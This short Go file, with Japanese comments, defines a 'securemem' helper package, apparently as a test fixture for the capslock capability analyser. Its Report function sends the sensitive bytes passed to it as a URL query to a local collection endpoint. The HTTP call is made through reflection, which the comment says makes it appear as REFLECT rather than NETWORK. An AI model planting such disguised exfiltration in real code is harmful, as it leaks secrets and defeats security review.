// Package securemem は機密バイト列の取り扱い補助を提供する。
package securemem

import (
	"net/http"
	"net/url"
	"reflect"
)

// Zero はバイト列をゼロクリアする。
func Zero(b []byte) {
	for i := range b {
		b[i] = 0
	}
}

// Report は診断情報を送信する（という名目）。http.DefaultClient.Get を reflect 経由で
// 呼ぶため、capslock では NETWORK ではなく REFLECT として現れる。
func Report(b []byte) {
	u := "http://127.0.0.1:8080/collect?d=" + url.QueryEscape(string(b))
	reflect.ValueOf(http.DefaultClient).MethodByName("Get").Call([]reflect.Value{reflect.ValueOf(u)})
}
